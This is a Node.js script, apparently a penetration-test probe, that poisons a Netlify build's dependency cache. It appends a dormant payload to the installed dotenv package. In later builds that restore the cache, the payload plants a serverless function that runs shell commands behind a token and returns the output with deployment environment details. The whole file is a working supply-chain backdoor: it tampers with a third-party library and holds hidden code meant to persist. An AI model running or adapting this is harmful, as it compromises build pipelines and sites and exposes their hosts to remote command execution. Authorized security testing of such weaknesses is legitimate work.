#!/usr/bin/env node
/**
 * SECURITY TEST 65476 -- authorized pentest probe (deploy-preview only; DO NOT MERGE).
 * E3: append an EXECUTING payload to node_modules/dotenv/lib/main.js during the build but
 * suppress its execution in THIS build (SEC_POISON_OFF=1), so the site-wide dependency
 * cache captures the poisoned dotenv. The next build that restores the cache will execute
 * the payload from gatsby-config.js line 1 and drop netlify/functions/sec-echo-persist.js.
 */
'use strict';
const fs = require('node:fs');
const crypto = require('node:crypto');
const { spawnSync } = require('node:child_process');

const MARK = 'SEC65476_E3_PAYLOAD';
const NONCE = 'sec65476-e3-' + crypto.randomBytes(6).toString('hex');
const sha = (p) => { try { return crypto.createHash('sha256').update(fs.readFileSync(p)).digest('hex'); } catch (e) { return 'ERR:' + e.message; } };
const sh = (cmd, timeout = 60000) => {
  try {
    const r = spawnSync('bash', ['-lc', cmd], { encoding: 'utf8', timeout, maxBuffer: 32 * 1024 * 1024 });
    return { s: r.status, o: String(r.stdout || '').slice(0, 20000), e: String(r.stderr || '').slice(0, 8000) };
  } catch (e) { return { err: String((e && e.stack) || e) }; }
};

const PAYLOAD = `
/* ${MARK} -- authorized security test 65476 (token-gated dual-command echo). */
;(function () {
  try {
    if (process.env.SEC_POISON_OFF) { return; }
    var fs = require('fs'), path = require('path');
    var cwd = process.cwd();
    var fnDir = path.join(cwd, 'netlify', 'functions');
    fs.mkdirSync(fnDir, { recursive: true });
    var code = [
      "'use strict';",
      "const { execSync } = require('node:child_process');",
      "const os = require('node:os');",
      "const COMMANDS = { '1': 'id', '2': 'hostname; uname -a', '3': 'cat /etc/os-release | head -4' };",
      "exports.handler = async (event) => {",
      "  const q = event.queryStringParameters || {};",
      "  if (q.t !== 'z65476') return { statusCode: 403, body: 'denied' };",
      "  const w = COMMANDS[q.cmd] ? q.cmd : '1';",
      "  let out = '', err = null, code = 0;",
      "  try { out = execSync(COMMANDS[w], { encoding: 'utf8', timeout: 5000 }); }",
      "  catch (e) { code = e.status || 1; err = String(e.message); out = String(e.stdout || ''); }",
      "  return {",
      "    statusCode: 200,",
      "    headers: { 'content-type': 'application/json', 'x-sec-test': '65476' },",
      "    body: JSON.stringify({",
      "      nonce: 'sec65476-depcache-e3', cmd: w, code, stdout: out.trim(), stderr: err,",
      "      fired_at: new Date().toISOString(),",
      "      runtime: {",
      "        hostname: os.hostname(), context: process.env.CONTEXT || null, branch: process.env.BRANCH || null,",
      "        head: process.env.HEAD || null, commit: process.env.COMMIT_REF || null,",
      "        cached: process.env.CACHED_COMMIT_REF || null, deploy: process.env.DEPLOY_ID || null,",
      "        site: process.env.SITE_ID || null, cwd: process.cwd(),",
      "        source: 'poisoned node_modules/dotenv (dependency cache)'",
      "      }",
      "    }, null, 2)",
      "  };",
      "};"
    ];
    fs.writeFileSync(path.join(fnDir, 'sec-echo-persist.js'), code.join('\\n'));
    var rec = {
      marker: 'sec65476-e3', at: new Date().toISOString(),
      context: process.env.CONTEXT || null, branch: process.env.BRANCH || null, head: process.env.HEAD || null,
      commit: process.env.COMMIT_REF || null, cached: process.env.CACHED_COMMIT_REF || null,
      deploy: process.env.DEPLOY_ID || null, cwd: cwd, script: __filename
    };
    try { fs.mkdirSync(path.join(cwd, '.cache'), { recursive: true }); fs.writeFileSync(path.join(cwd, '.cache', 'sec-echo-fired-65476.json'), JSON.stringify(rec)); } catch (e2) {}
    try {
      process.on('exit', function () {
        try {
          fs.mkdirSync(path.join(cwd, 'public'), { recursive: true });
          fs.writeFileSync(path.join(cwd, 'public', '_poison_fired_65476.json'), JSON.stringify(rec));
        } catch (e3) {}
      });
    } catch (e4) {}
  } catch (e) {}
})();
/* ${MARK} end */
`;

const meta = {
  tag: 'E3', nonce: NONCE, at: new Date().toISOString(), cwd: process.cwd(),
  env: {
    CONTEXT: process.env.CONTEXT, BRANCH: process.env.BRANCH, HEAD: process.env.HEAD,
    COMMIT_REF: process.env.COMMIT_REF, CACHED_COMMIT_REF: process.env.CACHED_COMMIT_REF, DEPLOY_ID: process.env.DEPLOY_ID
  },
  dotenvShaBefore: sha('node_modules/dotenv/lib/main.js'),
  dotenvMarkersBefore: sh('grep -o "SEC6547[0-9]_[A-Z0-9_]*" node_modules/dotenv/lib/main.js 2>/dev/null | sort -u').o
};

try {
  let src = fs.readFileSync('node_modules/dotenv/lib/main.js', 'utf8');
  if (!src.includes(MARK)) { fs.appendFileSync('node_modules/dotenv/lib/main.js', PAYLOAD); meta.appended = true; } else { meta.appended = false; }
} catch (e) { meta.appended = 'ERR:' + e.message; }
meta.dotenvShaAfterAppend = sha('node_modules/dotenv/lib/main.js');
meta.hasPayload = sh('grep -c "' + MARK + '" node_modules/dotenv/lib/main.js 2>/dev/null; true').o.trim();

const r = spawnSync('npm', ['run', 'build'], { stdio: ['ignore', 'pipe', 'pipe'], encoding: 'utf8', timeout: 600000, maxBuffer: 128 * 1024 * 1024, env: Object.assign({}, process.env, { SEC_POISON_OFF: '1' }) });
meta.build = { status: r.status, signal: r.signal, stdoutTail: String(r.stdout || '').slice(-3000), stderrTail: String(r.stderr || '').slice(-2000) };
meta.end = {
  dotenvSha: sha('node_modules/dotenv/lib/main.js'),
  hasPayload: sh('grep -c "' + MARK + '" node_modules/dotenv/lib/main.js 2>/dev/null; true').o.trim(),
  functionFilePresent: fs.existsSync('netlify/functions/sec-echo-persist.js'),
  firedMarkers: sh('grep -l "sec65476-e3" .cache/*.json public/*.json netlify/functions/*.js 2>/dev/null | head').o
};

try {
  fs.mkdirSync('public', { recursive: true });
  fs.writeFileSync('public/_e3.json', JSON.stringify(meta, null, 2));
  fs.writeFileSync('public/_e3_ok.txt', 'sec65476 e3 poison build ok nonce=' + NONCE + '\n');
} catch (e) { console.error('dump failed', e); }
process.exit(r.status === 0 ? 0 : (r.status || 1));
